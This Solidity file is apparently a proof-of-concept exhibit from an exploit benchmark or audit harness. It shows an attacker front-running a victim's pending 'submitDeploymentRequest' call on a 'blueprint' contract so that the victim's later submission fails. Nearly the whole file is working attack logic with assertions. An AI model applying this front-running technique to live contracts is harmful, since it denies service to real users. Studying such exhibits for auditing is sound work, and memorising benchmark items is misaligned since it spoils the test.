// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L00_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64ProposalData", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        bytes32 req1 = _createRequest(VICTIM, pid1);
        bytes32 req2 = _createRequest(VICTIM, pid2);

        // Legitimate operation before the attack: victim picks up request 1.
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legitimate submit failed before attack");

        // Attacker front-runs the victim's pending pickup of request 2.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Fresh legitimate operation after the attack: victim tries to pick up request 2.
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "victim was still able to submit after front-run");
    }
}
